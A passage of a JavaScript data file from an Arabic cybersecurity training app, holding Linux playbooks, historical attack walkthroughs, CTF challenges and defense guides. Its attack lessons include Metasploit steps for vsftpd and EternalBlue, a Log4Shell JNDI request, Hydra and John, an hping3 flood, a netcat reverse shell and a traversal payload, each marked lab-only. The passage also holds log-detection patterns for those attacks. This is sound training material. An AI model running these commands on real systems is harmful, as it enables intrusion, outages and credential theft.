      ['رسائل الكيرنل', 'dmesg | tail -20', 'آخر رسائل الهاردوير'],
      ['آخر لوجز النظام', 'journalctl -n 50', ''],
      ['إعادة تشغيل', 'sudo reboot', ''],
      ['إطفاء', 'sudo shutdown now', 'أو shutdown -h +10 بعد 10 دقايق']
    ]},
    { title: '🛡️ فحص أمان سريع', steps: [
      ['مين داخل دلوقت', 'w', 'ومين بيعمل إيه'],
      ['آخر محاولات دخول فاشلة', 'sudo lastb | head', 'محاولات تخمين كلمات المرور'],
      ['بورتات مستمعة ومين فاتحها', 'sudo ss -tulpn', 'خدمات معرضة للشبكة'],
      ['عمليات شغالة كـroot', 'ps aux | grep root', ''],
      ['مهام مجدولة لكل المستخدمين', 'sudo ls -la /etc/cron*', 'أماكن اختباء شائعة'],
      ['ملفات اتعدلت مؤخرًا', 'find /etc -mtime -1 2>/dev/null', 'تغييرات إعدادات حديثة'],
      ['حسابات بصلاحية root', "awk -F: '$3==0 {print $1}' /etc/passwd", 'لازم يبقى root بس'],
      ['هاش ملف للتحقق', 'sha256sum file.txt', 'مقارنة بصمة الملف'],
      ['جدار الحماية UFW', 'sudo ufw status verbose', 'القواعد الحالية'],
      ['قواعد iptables', 'sudo iptables -L -n', '']
    ]}
  ];
  var LINUX_PLAYBOOKS = LINUX_SECTIONS.map(function (sec) {
    return {
      id: 'linux-' + sec.title,
      title: sec.title,
      steps: sec.steps.map(function (st) {
        return { title: st[0], cmd: st[1], expect: st[2] || '' };
      })
    };
  });

  /* Beginner guide shown at the top of the Linux machine. */
  var LINUX_GUIDE = [
    { title: 'إيه هو التيرمينال؟',
      body: 'التيرمينال هو المكان اللي بتكلم فيه لينكس بالنص بدل الماوس. بتكتب أمر، تدوس Enter، وهو ينفذ ويرد عليك. كل أوامر الماشين دي بتتكتب هناك، وزر النسخ جنب كل أمر بيجهزهولك تلصقه على طول.' },
    { title: 'الأمر بيتكون من إيه؟',
      body: 'أي أمر غالبًا 3 حتت: اسم الأمر، وبعده اختيارات تبدأ بشرطة (زي ‎-la‎)، وبعده الهدف (ملف أو مجلد). مثال: ‎ls -la /home‎ يعني اعرض كل ملفات مجلد home بالتفاصيل. الاختيارات بتغيّر طريقة شغل الأمر، مش الأمر نفسه.' },
    { title: 'المسارات: مطلق ونسبي',
      body: 'المسار المطلق يبدأ بـ/ من جذر النظام، زي ‎/etc/passwd‎. المسار النسبي من مكانك الحالي، زي ‎folder/file.txt‎. النقطة . يعني هنا، و.. يعني المجلد اللي فوق، و~ يعني مجلد البيت بتاعك.' },
    { title: 'إيه هي sudo؟',
      body: 'sudo بتديك صلاحيات المدير (root) لأمر واحد. هتحتاجها في التثبيت وتعديل ملفات النظام. استخدمها بس لما الأمر يطلبها فعلًا، لأن الغلطة بصلاحيات المدير ممكن تبوّظ النظام.' },
    { title: 'أوامر خطيرة خلي بالك منها',
      body: '‎rm -rf‎ بيمسح من غير ما يسأل ومفيش تراجع. قبل أي حذف، اتأكد من المسار بـpwd وls. ومتشغّلش سكربت من النت على طول من غير ما تقراه.' },
    { title: 'لو نسيت أمر أو اختياراته',
      body: 'اكتب ‎man‎ وبعده اسم الأمر (زي ‎man ls‎) يفتح الدليل الكامل، وq للخروج. أو ‎ls --help‎ لملخص سريع. وسهم فوق في الكيبورد بيرجع أوامرك اللي فاتت، وTab بيكمل أسماء الملفات لوحده.' },
    { title: 'خطة تعلم من الصفر',
      body: 'ابدأ بقسم التنقل والملفات وجرّب كل أمر بإيدك، وبعده عرض النصوص والبحث، وبعده الصلاحيات والمستخدمين. بعد كده العمليات والشبكة، وسيب فحص الأمان للآخر. علّم على كل أمر جرّبته عشان تشوف تقدمك في حلقة الداشبورد.' }
  ];

  /* ---------- Famous real-world attacks, for lab practice ----------
     Each section: what happened, how it worked, the commands to
     reproduce the technique on YOUR OWN lab machines only, and the
     defense. Historical/educational; never use on real targets. */
  var FAMOUS_ATTACKS = [
    { title: '📘 قبل ما تبدأ', steps: [
      ['القاعدة الذهبية', '', 'كل اللي هنا تطبقه على ماشينز اللاب بتاعتك بس (زي Metasploitable) أو بيئة مصرح لك رسميًا تختبرها. تطبيق نفس الأوامر على أجهزة ناس تانية جريمة، حتى لو نيتك التعلم.'],
      ['إزاي تقرأ كل هجوم', '', 'كل قسم فيه: القصة حصلت إمتى وإزاي، الأوامر اللي تعيد بيها التقنية في اللاب، وفي الآخر الدفاع عشان تفهم الصورة كاملة زي المحترفين.'],
      ['جهّز اللاب', 'ping -c 3 {IP}', 'اتأكد إن ماشين اللاب شغالة وبترد عليك قبل أي تطبيق']
    ]},
    { title: '🐛 vsftpd Backdoor — الباب الخلفي (2011)', steps: [
      ['القصة', '', 'حد زرع باب خلفي في كود vsftpd 2.3.4 نفسه، فأي سيرفر FTP بالإصدار ده بقى مفتوح: يوزر فيه :) بيفتح شل على بورت 6200. درس: سلسلة التوريد نفسها ممكن تتخترق.'],
      ['التأكد من الإصدار', 'nmap -sV -p 21 {IP}', 'لازم يظهر vsftpd 2.3.4'],
      ['الهجوم بـMetasploit', 'msfconsole', 'وبعدين: use exploit/unix/ftp/vsftpd_234_backdoor'],
      ['تحديد الهدف والتشغيل', 'set RHOSTS {IP}', 'وبعدين run — هتفتح جلسة شل'],
      ['التأكد من الصلاحيات', 'whoami && id', 'غالبًا root على طول'],
      ['الدفاع', '', 'حدّث البرامج من مصادر رسمية، وراقب البورتات الغريبة المفتوحة (زي 6200) على سيرفراتك']
    ]},
    { title: '🪟 EternalBlue وWannaCry (2017)', steps: [
      ['القصة', '', 'ثغرة في SMB بتاع ويندوز (MS17-010) اتسربت من أدوات NSA، وبعدها بشهر فيروس الفدية WannaCry ضرب 200 ألف جهاز في 150 دولة وشلّ مستشفيات بريطانيا. درس: التحديثات الأمنية مش رفاهية.'],
      ['فحص بورتات SMB', 'nmap -p 139,445 {IP}', 'SMB مفتوح هو باب الهجوم'],
      ['كشف الثغرة بسكربت Nmap', 'nmap --script smb-vuln-ms17-010 -p 445 {IP}', 'بيقولك الجهاز مصاب ولا لأ من غير هجوم'],
      ['الهجوم في اللاب', 'msfconsole', 'use exploit/windows/smb/ms17_010_eternalblue وبعدين set RHOSTS {IP} ثم run'],
      ['الدفاع', '', 'حدّث ويندوز، واقفل SMBv1، وما تعرضش بورت 445 على النت أبدًا']
    ]},
    { title: '☕ Log4Shell (2021)', steps: [
      ['القصة', '', 'ثغرة في مكتبة Log4j بتاعة جافا خلت أي مدخل يتلوج (زي اسم مستخدم) يقدر ينفذ كود عن بعد. ضربت ملايين السيرفرات لأن المكتبة موجودة في كل حتة. أخطر ثغرة في سنين.'],
      ['فكرة الهجوم', '', 'المهاجم بيكتب نص شكله ${jndi:ldap://attacker/a} في أي خانة، والسيرفر بيروح يجيب كود من بره وينفذه'],
      ['فحص خدمة ويب في اللاب', 'nmap -sV -p 80,8080 {IP}', 'اعرف السيرفر شغال بإيه الأول'],
      ['تجربة الطلب في اللاب', 'curl -A \'${jndi:ldap://127.0.0.1/a}\' http://{IP}/', 'على سيرفر لاب مصاب بس، ولاحظ اللوجز عندك'],
      ['الدفاع', '', 'حدّث Log4j لآخر إصدار، وافلتر المدخلات، وامنع السيرفر يتصل بره من غير داعي']
    ]},
    { title: '💔 Heartbleed (2014)', steps: [
      ['القصة', '', 'غلطة في OpenSSL خلت أي حد يطلب من السيرفر حتة من ذاكرته، بما فيها كلمات مرور ومفاتيح تشفير. ثلثين مواقع النت كانت مصابة.'],
      ['كشف الثغرة بـNmap', 'nmap --script ssl-heartbleed -p 443 {IP}', 'على سيرفر لاب بتاعك بس'],
      ['الدفاع', '', 'حدّث OpenSSL، وغيّر الشهادات والمفاتيح بعد التحديث لأن القديمة ممكن تكون اتسربت']
    ]},
    { title: '🐚 Shellshock (2014)', steps: [
      ['القصة', '', 'ثغرة في Bash عمرها 25 سنة: متغيرات بيئة مصممة بشكل معين بتنفذ أوامر. ضربت سيرفرات ويب كتير بتستخدم CGI.'],
      ['اختبار جهازك', 'env x=\'() { :;}; echo VULNERABLE\' bash -c "echo test"', 'لو ظهرت VULNERABLE يبقى Bash مصاب'],
      ['الدفاع', '', 'حدّث Bash، وما تمررش مدخلات مستخدم لمتغيرات بيئة']
    ]},
    { title: '💉 SQL Injection — حقن قواعد البيانات', steps: [
      ['القصة', '', 'أشهر هجوم ويب في التاريخ: مدخل مش متفلتر بيتحول لأمر SQL. بيه اتسربت بيانات شركات كبرى زي TalkTalk وEquifax جزئيًا.'],
      ['التجربة الكلاسيكية في اللاب', '', 'في خانة دخول تطبيق لاب ضعيف، جرّب: \' OR \'1\'=\'1 — لو دخلت من غير كلمة مرور يبقى مصاب'],
      ['فحص سيرفر الويب', 'nmap -sV -p 80,3306 {IP}', 'ويب + MySQL مفتوحين = سطح هجوم'],
      ['الدفاع', '', 'استخدم Prepared Statements دايمًا، وما تبنيش استعلامات بلصق نصوص المستخدم']
    ]},
    { title: '🔨 Brute Force — تخمين كلمات المرور', steps: [
      ['القصة', '', 'هجمات كتير نجحت بس لأن كلمة المرور كانت ضعيفة أو افتراضية. فيروس Mirai (2016) عمل جيش من كاميرات وراوترات بكلمات مرور مصنع معروفة وعطّل نص النت في أمريكا.'],
      ['اعمل ملف اليوزرز بنفسك', 'nano users.txt', 'يوزر في كل سطر'],
      ['اعمل ملف كلمات المرور بنفسك', 'nano passwords.txt', 'كلمة في كل سطر'],
      ['الهجوم على SSH اللاب', 'hydra -L users.txt -P passwords.txt ssh://{IP}', 'على ماشين اللاب بس'],
      ['الدفاع', '', 'كلمات مرور طويلة، قفل بعد محاولات فاشلة، ودخول بمفتاح SSH بدل كلمة المرور']
    ]},
    { title: '🔓 كسر الهاشات بـJohn', steps: [
      ['القصة', '', 'لما قاعدة بيانات تتسرب، كلمات المرور بتكون هاشات. المهاجم بيكسر الضعيفة منها أوفلاين من غير ما السيرفر يحس. عشان كده تسريب واحد بيفتح حسابات في حتت تانية.'],
      ['اعمل ملف الهاش بنفسك', 'nano hash.txt', 'حط هاش تجريبي من عندك'],
      ['الكسر بقاموس', 'john --wordlist=passwords.txt hash.txt', ''],
      ['عرض اللي اتكسر', 'john --show hash.txt', ''],
      ['الدفاع', '', 'خزّن كلمات المرور بـbcrypt أو Argon2 مع Salt، وكلمات مرور طويلة ما بتتكسرش عمليًا']
    ]},
    { title: '🎭 MITM — الرجل في المنتصف', steps: [
      ['القصة', '', 'على شبكة محلية، المهاجم بيخدع الأجهزة إنه هو الراوتر (ARP Spoofing) فيعدي الترافيك من عنده. بيها اتسرقت جلسات وحسابات على واي فاي مفتوح.'],
      ['شوف أجهزة شبكتك', 'nmap -sn 192.168.1.0/24', 'على شبكتك انت بس'],
      ['جدول ARP قبل الهجوم', 'ip neigh', 'لاحظ MAC الراوتر الحقيقي'],
      ['الدفاع', '', 'HTTPS في كل حتة بيكسر الهجوم ده، وتجنب الواي فاي المفتوح أو استخدم VPN']
    ]},
    { title: '🌊 SYN Flood — إغراق الخدمة', steps: [
      ['القصة', '', 'هجمات حجب الخدمة DDoS عطّلت مواقع عملاقة (GitHub 2018 وصل 1.35 تيرابت/ثانية). الفكرة: إغراق السيرفر بطلبات نصف مفتوحة لحد ما يقع.'],
      ['تجربة محدودة في اللاب', 'sudo hping3 -S --flood -p 80 {IP}', 'على ماشين اللاب بس ولمدة قصيرة، Ctrl+C للوقف'],
      ['لاحظ الأثر', 'ping -c 4 {IP}', 'الرد بيبطأ أو يقطع وقت الإغراق'],
      ['الدفاع', '', 'SYN Cookies في الكيرنل، وRate Limiting، وخدمات حماية DDoS للمواقع الكبيرة']
    ]},
    { title: '🐄 Dirty COW — رفع الصلاحيات (2016)', steps: [
      ['القصة', '', 'ثغرة في كيرنل لينكس عمرها 9 سنين خلت أي مستخدم عادي يبقى root. درس: حتى الكيرنل نفسه فيه ثغرات، والتحديث المستمر حماية.'],
      ['اعرف إصدار الكيرنل', 'uname -r', 'الإصدارات القديمة قبل 2016 هي المصابة'],
      ['ملفات SUID لرفع الصلاحيات', 'find / -perm -4000 2>/dev/null', 'أول حاجة بيدور عليها المهاجم بعد الدخول'],
      ['أنا أقدر أعمل إيه بـsudo', 'sudo -l', 'صلاحيات زيادة ممكن تتحول لـroot'],
      ['الدفاع', '', 'حدّث الكيرنل، وقلل صلاحيات المستخدمين وبرامج SUID على قد ما تقدر']
    ]},
    { title: '🕸️ Reverse Shell — الشل العكسي', steps: [
      ['القصة', '', 'بدل ما المهاجم يدخل للجهاز، الجهاز المصاب هو اللي بيتصل بالمهاجم. كده بيعدي من جدران حماية كتير لأن الاتصال طالع لبره. أساس أغلب الاختراقات الحديثة.'],
      ['افتح مستمع على جهازك', 'nc -lvnp 4444', 'استنى الاتصال ييجي'],
      ['من ماشين اللاب اتصل', 'nc {IP} 4444 -e /bin/bash', 'غيّر IP لعنوان جهازك انت'],
      ['الدفاع', '', 'راقب الاتصالات الطالعة الغريبة، وامنع البرامج تتصل بره من غير داعي']
    ]},
    { title: '📤 رفع Webshell', steps: [
      ['القصة', '', 'لو موقع بيسمح برفع ملفات من غير تحقق، المهاجم بيرفع ملف كود بدل صورة وينفذ أوامر من المتصفح. من أقدم وأشهر طرق اختراق المواقع.'],
      ['فحص موقع اللاب', 'nmap -sV -p 80 {IP}', 'اعرف نوع السيرفر الأول'],
      ['الدفاع', '', 'اتحقق من نوع الملف بمحتواه مش اسمه، وخزّن المرفوعات بره مجلد الويب، وامنع تنفيذ الكود فيها']
    ]},
    { title: '🗂️ Directory Traversal وLFI', steps: [
      ['القصة', '', 'مدخل فيه ../ بيطلع بره مجلد الموقع ويقرأ ملفات النظام. بيها اتسربت ملفات إعدادات وكلمات مرور من مواقع كتير.'],
      ['التجربة في اللاب', 'curl "http://{IP}/page?file=../../../../etc/passwd"', 'على تطبيق لاب ضعيف بس'],
      ['الدفاع', '', 'ما تستخدمش مدخلات المستخدم كمسارات ملفات مباشرة، واعمل قائمة بيضاء بالملفات المسموحة']
    ]},
    { title: '🏭 Stuxnet (2010)', steps: [
      ['القصة', '', 'أول سلاح سيبراني معروف: فيروس ضرب أجهزة طرد مركزي إيرانية ودمرها فعليًا، وانتشر بـUSB وثغرات Zero-Day. غيّر مفهوم الحرب نفسها.'],
      ['الدرس', '', 'حتى الأنظمة المعزولة عن النت بتتضرب لو دخلها USB مجهول. العزل مش حماية كاملة.'],
      ['الدفاع', '', 'تحكم في منافذ USB، وافحص أي وسيط خارجي، واعزل شبكات التحكم الصناعي بصرامة']
    ]},
    { title: '☀️ SolarWinds (2020)', steps: [
      ['القصة', '', 'مهاجمون زرعوا باب خلفي في تحديث رسمي لبرنامج إدارة شبكات، فوصلوا لآلاف الشركات والحكومات الأمريكية من باب الثقة نفسه. أخطر هجوم سلسلة توريد في التاريخ.'],
      ['الدرس', '', 'التحديث الرسمي نفسه ممكن يكون مخترق. الثقة العمياء في أي مورد خطر.'],
      ['الدفاع', '', 'راقب سلوك البرامج بعد التحديث، وقلل صلاحيات أدوات الإدارة، وافترض الاختراق دايمًا (Zero Trust)']
    ]},
    { title: '⛽ Colonial Pipeline (2021)', steps: [
      ['القصة', '', 'فدية وقفت أكبر خط أنابيب وقود في أمريكا أيام، والدخول كان بكلمة مرور VPN مسربة لحساب قديم من غير تحقق بخطوتين.'],
      ['الدرس', '', 'حساب واحد قديم منسي + كلمة مرور مسربة = كارثة وطنية.'],
      ['الدفاع', '', 'تحقق بخطوتين على كل دخول عن بعد، واقفل الحسابات القديمة، وراقب كلمات المرور المسربة']
    ]},
    { title: '🎣 التصيد والهندسة الاجتماعية', steps: [
      ['القصة', '', 'اختراق تويتر 2020 وحسابات مشاهير ما كانش ثغرة تقنية: مكالمات خدعت موظفين. الإنسان دايمًا الحلقة الأضعف.'],
      ['الدرس', '', 'أقوى جدار حماية ما بيحميش من موظف بيصدق مكالمة مقنعة.'],
      ['الدفاع', '', 'تحقق بخطوتين، وتدريب مستمر، وقاعدة ثابتة: ما حدش يطلب كلمة مرورك أبدًا، حتى لو قال إنه من الدعم']
    ]}
  ];

  /* ---------- CTF challenges: flags + points ----------
     Flags are stored as djb2 hashes of the normalized answer
     (trimmed, lowercase), never in plain text. */
  var CTF_CHALLENGES = [
    { id: 'b64', cat: 'ترميز', points: 50, title: 'أول علم',
      desc: 'فك ترميز النص ده: ZmxhZ3tiYXNlNjRfbWFzdGVyfQ==',
      hint: 'ده Base64. جرّب: echo النص | base64 -d',
      flagHash: '5ad0e9a7' },
    { id: 'hex', cat: 'ترميز', points: 50, title: 'صياد الهيكس',
      desc: 'حوّل الهيكس ده لنص: 666c61677b6865785f68756e7465727d',
      hint: 'كل حرفين = بايت واحد. جرّب: echo النص | xxd -r -p',
      flagHash: 'cfcf6731' },
    { id: 'rot13', cat: 'ترميز', points: 75, title: 'لفة 13',
      desc: 'فك الشفرة: synt{ebg13_rnfl}',
      hint: 'كل حرف اتحرك 13 خطوة في الأبجدية (ROT13)',
      flagHash: 'c4450581' },
    { id: 'caesar', cat: 'ترميز', points: 100, title: 'قيصر',
      desc: 'فك الشفرة: iodj{fdhvdu_vkliw} — الإزاحة 3',
      hint: 'ارجع بكل حرف 3 خطوات لورا',
      flagHash: 'a294ef43' },
    { id: 'reverse', cat: 'ترميز', points: 50, title: 'بالمقلوب',
      desc: 'النص ده مقلوب: }sdrawkcab{galf',
      hint: 'اقراه من الآخر للأول، أو: echo النص | rev',
      flagHash: 'd51bfea9' },
    { id: 'url', cat: 'ويب', points: 75, title: 'رابط مشفر',
      desc: 'فك ترميز الرابط: flag%7Burl%20decoded%7D',
      hint: '%7B يعني { و%20 يعني مسافة',
      flagHash: '95ff8352' },
    { id: 'binary', cat: 'ترميز', points: 100, title: 'عقل ثنائي',
      desc: 'الباينري ده بيبدأ العلم: 01100110 01101100 01100001 01100111 وبعده {binary_brain}. اكتب العلم كامل.',
      hint: 'الأربع بايتات دول بيتهجوا flag',
      flagHash: '4d6e3a47' },
    { id: 'md5', cat: 'كلمات مرور', points: 100, title: 'هاش مشهور',
      desc: 'الهاش ده MD5 لكلمة مرور ضعيفة مشهورة: 5f4dcc3b5aa765d61d8327deb882cf99 — هي إيه؟',
      hint: 'أشهر كلمة مرور ضعيفة في العالم، واسمها على اسمها',
      flagHash: '17f6dc38' },
    { id: 'linux1', cat: 'Linux', points: 50, title: 'شوف كل حاجة',
      desc: 'إيه الأمر اللي يعرض كل الملفات بما فيها المخفية بالتفاصيل؟',
      hint: 'ls مع اختيارين: واحد للتفاصيل وواحد للمخفي',
      flagHash: '0bff847e' },
    { id: 'linux2', cat: 'Linux', points: 75, title: 'خلّيه يشتغل',
      desc: 'عندك سكربت مش راضي يشتغل. إيه الأمر اللي يديله صلاحية تنفيذ؟ (اكتب الأمر من غير اسم الملف)',
      hint: 'chmod وجنبه + وحرف التنفيذ',
      flagHash: '25239bf3' },
    { id: 'linux3', cat: 'Linux', points: 75, title: 'دوّر جوه الملفات',
      desc: 'إيه الأمر اللي يبحث عن كلمة جوه كل ملفات مجلد؟ (الأمر والاختيار بس)',
      hint: 'grep مع اختيار البحث المتداخل',
      flagHash: '0dbbca72' },
    { id: 'passwd', cat: 'Linux', points: 50, title: 'ملف المستخدمين',
      desc: 'إيه المسار الكامل للملف اللي فيه حسابات المستخدمين؟',
      hint: 'في /etc واسمه passwd',
      flagHash: '53c21791' },
    { id: 'shadow', cat: 'Linux', points: 100, title: 'ملف الهاشات',
      desc: 'وإيه المسار الكامل للملف اللي فيه هاشات كلمات المرور؟',
      hint: 'اسمه على اسم الظل بالإنجليزي',
      flagHash: '5b361d65' },
    { id: 'sudo', cat: 'Linux', points: 50, title: 'المدير',
      desc: 'مين المستخدم صاحب أعلى صلاحيات في لينكس؟',
      hint: 'الجذر بالإنجليزي',
      flagHash: '7c9d79a9' },
    { id: 'nmap1', cat: 'شبكات', points: 100, title: 'اقرأ الفحص',
      desc: 'افحص ماشين اللاب بـnmap -sV واكتب اسم وإصدار خدمة FTP زي ما هيظهر بالظبط (مثال: apache 2.2.8).',
      hint: 'البورت 21، والإصدار اللي فيه الباب الخلفي المشهور',
      flagHash: 'f2e316b1' },
    { id: 'samba', cat: 'شبكات', points: 100, title: 'إصدار سامبا',
      desc: 'من فحص ماشين اللاب، إيه إصدار Samba اللي شغال؟ (أرقام بس)',
      hint: 'بورت 139 أو 445، والإصدار 3.0 وحاجة',
      flagHash: '8231a086' },
    { id: 'ssh', cat: 'شبكات', points: 50, title: 'بورت SSH',
      desc: 'SSH بيشتغل على بورت كام افتراضيًا؟',
      hint: 'رقم من خانتين، أولهم 2',
      flagHash: '005970e9' },
    { id: 'dns', cat: 'شبكات', points: 50, title: 'بورت DNS',
      desc: 'DNS بيشتغل على بورت كام؟',
      hint: 'رقم من خانتين، أولهم 5',
      flagHash: '0059714d' },
    { id: 'http', cat: 'شبكات', points: 50, title: 'بورت الويب',
      desc: 'HTTP بيشتغل على بورت كام افتراضيًا؟',
      hint: 'رقم مدوّر مشهور',
      flagHash: '005971ad' },
    { id: 'morse', cat: 'ترميز', points: 125, title: 'مورس',
      desc: 'فك مورس: ..-. .-.. .- --. وبعده {morse_code}. اكتب العلم كامل.',
      hint: 'الأربع حروف الأولى بيتهجوا flag',
      flagHash: '323892d7' },
    { id: 'jwt', cat: 'ويب', points: 150, title: 'ثغرة JWT',
      desc: 'في هجوم JWT مشهور، المهاجم بيغيّر خوارزمية التوقيع لإيه عشان السيرفر يقبل توقيع فاضي؟',
      hint: 'كلمة إنجليزية معناها "مفيش"',
      flagHash: '7c9b47f5' }
  ];
  function hashFlag(text) {
    var s = String(text || '').trim().toLowerCase();
    var h = 5381;
    for (var i = 0; i < s.length; i++) {
      h = ((h * 33) + s.charCodeAt(i)) >>> 0;
    }
    var hex = h.toString(16);
    while (hex.length < 8) hex = '0' + hex;
    return hex;
  }

  /* ---------- Defense: detect attacks and respond ----------
     Educational blue-team content: signs of compromise, the
     commands to look, and how to respond and harden. */
  var DEFENSE_PLAYBOOKS = [
    { title: '📘 عقلية المدافع', steps: [
      ['افترض الاختراق', '', 'المحترف ما بيقولش "أنا محمي"، بيقول "لو حد دخل، هعرف منين؟" الكشف السريع بيقلل الضرر أكتر من أي جدار حماية.'],
      ['اعرف الطبيعي الأول', '', 'مش هتعرف الغريب غير لما تعرف شكل جهازك وهو سليم: البورتات المفتوحة، المستخدمين، العمليات. سجّل الأساس ده وقارن بيه.'],
      ['اللوجز هي عينيك', '', 'كل حاجة بتتسجل: دخول ناجح وفاشل، أوامر sudo، طلبات الويب. المهاجم اللي يمسح اللوجز بيأكد إنه كان موجود.'],
      ['خطوات الاستجابة الخمسة', '', 'احتواء (اعزل الجهاز) ← تحقيق (حصل إيه وإمتى) ← إزالة (نضّف السبب) ← استرجاع (رجّع الخدمة) ← دروس (اقفل الباب اللي دخلوا منه). ما تبدأش بالتنضيف قبل ما تفهم.']
    ]},
    { title: '👀 علامات الاختراق', steps: [
      ['محاولات دخول فاشلة كتير', 'sudo grep "Failed password" /var/log/auth.log | tail -n 20', 'مئات المحاولات من IP واحد = هجوم تخمين شغال'],
      ['مين دخل بنجاح', 'last -n 20', 'دخول من IP غريب أو وقت غريب = علامة خطر'],
      ['مين داخل دلوقت', 'who', 'مستخدم ما تعرفوش = اتحرك فورًا'],
      ['أوامر sudo اتنفذت', 'sudo grep sudo /var/log/auth.log | tail -n 20', 'صلاحيات اتاخدت من غير ما تعرف'],
      ['حسابات جديدة', 'awk -F: \'$3 >= 1000 {print $1}\' /etc/passwd', 'حساب ما عملتوش انت = باب خلفي محتمل'],
      ['ملفات اتعدلت قريب', 'find /etc -mtime -2 -type f 2>/dev/null', 'تعديلات نظام ما عملتهاش = تحقيق فوري']
    ]},
    { title: '🔌 البورتات والاتصالات', steps: [
      ['كل البورتات اللي بتسمع', 'sudo ss -tulpn', 'بورت ما تعرفوش بيستمع = خدمة غريبة أو باب خلفي'],
      ['اتصالات طالعة دلوقت', 'ss -tnp state established', 'اتصال لعنوان غريب ممكن يكون Reverse Shell'],
      ['عمليات بتستهلك كتير', 'top', 'عملية مجهولة واخدة المعالج = ممكن تعدين عملات أو هجوم'],
      ['كل العمليات ومين مشغلها', 'ps aux --sort=-%cpu | head -n 15', 'دور على أسماء غريبة أو مسارات /tmp'],
      ['مهام مجدولة غريبة', 'crontab -l; ls /etc/cron.d/', 'المهاجم بيزرع مهمة ترجع تشغله كل فترة (Persistence)']
    ]},
    { title: '🌐 كشف هجمات الويب', steps: [
      ['طلبات غريبة في لوج الويب', 'sudo grep -iE "union select|\\.\\./|jndi" /var/log/apache2/access.log | head', 'علامات SQL Injection وTraversal وLog4Shell'],
      ['أخطاء 404 كتير من IP واحد', 'sudo awk \'$9 == 404 {print $1}\' /var/log/apache2/access.log | sort | uniq -c | sort -nr | head', 'حد بيمسح الموقع يدور على ثغرات'],
      ['ملفات اترفعت وتنفذت', 'find /var/www -name "*.php" -mtime -7 2>/dev/null', 'ملف كود جديد في مجلد الرفع = Webshell غالبًا'],
      ['أكتر IPs بتطلب', 'sudo awk \'{print $1}\' /var/log/apache2/access.log | sort | uniq -c | sort -nr | head', 'إغراق أو مسح من مصدر واحد']
    ]},
    { title: '🔨 كشف التخمين وإيقافه', steps: [
      ['عدّ محاولات كل IP', 'sudo grep "Failed password" /var/log/auth.log | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -nr | head', 'مين بيخمن عليك وكام مرة'],
      ['ثبّت fail2ban', 'sudo apt install fail2ban', 'بيحظر الـIP بعد محاولات فاشلة تلقائيًا'],
      ['شوف المحظورين', 'sudo fail2ban-client status sshd', 'قائمة اللي اتحظروا من SSH'],
      ['اقفل الدخول بكلمة مرور', '', 'في /etc/ssh/sshd_config خلّي PasswordAuthentication no وادخل بمفتاح SSH بس — التخمين يموت']
    ]},
    { title: '🧱 الجدار الناري', steps: [
      ['حالة الجدار الناري', 'sudo ufw status verbose', 'إيه المسموح وإيه المقفول'],
      ['فعّله واقفل اللي داخل', 'sudo ufw default deny incoming', 'وبعدين اسمح بس باللي محتاجه'],
      ['اسمح بـSSH بس', 'sudo ufw allow ssh', 'قاعدة واحدة واضحة بدل فتح كل حاجة'],
      ['شغّله', 'sudo ufw enable', 'اتأكد إن SSH مسموح قبل ما تشغله عشان ما تقفلش على نفسك']
    ]},
    { title: '🩹 التحديثات والثغرات', steps: [
      ['حدّث كل حاجة', 'sudo apt update && sudo apt upgrade', 'أغلب الاختراقات من ثغرات معروفة ومتاح إصلاحها'],
      ['إصدار الكيرنل', 'uname -r', 'كيرنل قديم = ثغرات رفع صلاحيات معروفة'],
      ['فحص أمني شامل بـLynis', 'sudo apt install lynis && sudo lynis audit system', 'تقرير بنقاط الضعف وإزاي تصلحها'],
      ['فحص روتكيت', 'sudo apt install rkhunter && sudo rkhunter --check', 'يدور على أبواب خلفية وملفات معدلة']
    ]},
    { title: '🦠 لو شكيت في اختراق', steps: [
      ['اعزل الجهاز', '', 'افصل الشبكة فورًا بس ما تطفيش الجهاز: الذاكرة فيها أدلة هتضيع لو طفيت'],
      ['وثّق قبل ما تنضف', 'who; last -n 20; sudo ss -tulpn; ps aux', 'صوّر أو احفظ النتائج: مين دخل، إيه شغال، إيه مفتوح'],
      ['غيّر كلمات المرور من جهاز تاني سليم', '', 'لو غيرتها من الجهاز المصاب، المهاجم هيشوف الجديدة'],
      ['ما تثقش في التنضيف بس', '', 'بعد اختراق حقيقي، الأأمن إعادة تثبيت النظام من الصفر واسترجاع البيانات من نسخة احتياطية نظيفة'],
      ['اقفل الباب اللي دخلوا منه', '', 'حدّث، غيّر كلمات المرور، فعّل تحقق بخطوتين، وراقب اللوجز فترة بعدها']
    ]},
    { title: '💾 النسخ الاحتياطي ضد الفدية', steps: [
      ['قاعدة 3-2-1', '', '3 نسخ، على وسيطين مختلفين، وواحدة بره المكان (أوفلاين أو سحابة). الفدية ما تقدرش تشفر نسخة مش واصلة للجهاز.'],
      ['نسخة من مجلد مهم', 'tar -czf backup-$(date +%F).tar.gz ~/important', 'غيّر المسار لمجلدك، وانقل النسخة بره الجهاز'],
      ['جرّب الاسترجاع', '', 'نسخة ما جربتش ترجعها = نسخة مش موجودة. جرّب كل فترة.'],
      ['لو الفدية ضربت', '', 'ما تدفعش: الدفع ما بيضمنش فك التشفير وبيشجعهم. اعزل، بلّغ، واسترجع من النسخة الاحتياطية.']
    ]},
    { title: '🎣 كشف التصيد', steps: [
      ['بص على الدومين حرف حرف', '', 'المهاجم بيستخدم دومين شبه الحقيقي: paypa1 بدل paypal. حرف واحد بيفرق.'],
      ['الاستعجال علامة', '', '"حسابك هيتقفل خلال ساعة" = ضغط عشان ما تفكرش. خد وقتك واتحقق من مصدر رسمي.'],
      ['ما تدخلش من لينك الإيميل', '', 'افتح الموقع بنفسك من المتصفح أو التطبيق الرسمي، مش من اللينك اللي جالك.'],
      ['تحقق بخطوتين', '', 'حتى لو كلمة المرور اتسرقت بالتصيد، الخطوة التانية بتوقف المهاجم.']
    ]},
    { title: '📡 مراقبة الشبكة', steps: [
      ['مين على شبكتك', 'nmap -sn 192.168.1.0/24', 'جهاز ما تعرفوش على شبكتك = تحقيق'],
      ['التقط ترافيك بورت معين', 'sudo tcpdump -i any port 53 -c 20', 'طلبات DNS غريبة ممكن تكون تسريب بيانات'],
      ['جدول ARP', 'ip neigh', 'MAC الراوتر اتغير فجأة = احتمال MITM'],
      ['راوتر محمي', '', 'كلمة مرور قوية للراوتر والواي فاي (WPA2/WPA3)، واقفل WPS، وحدّث فيرموير الراوتر']
    ]},
    { title: '🏋️ تدريب عملي للمدافع', steps: [
      ['اعمل خط أساس لجهازك', 'sudo ss -tulpn > ~/baseline-ports.txt', 'سجّل الطبيعي عشان تلاحظ الغريب بعدين'],
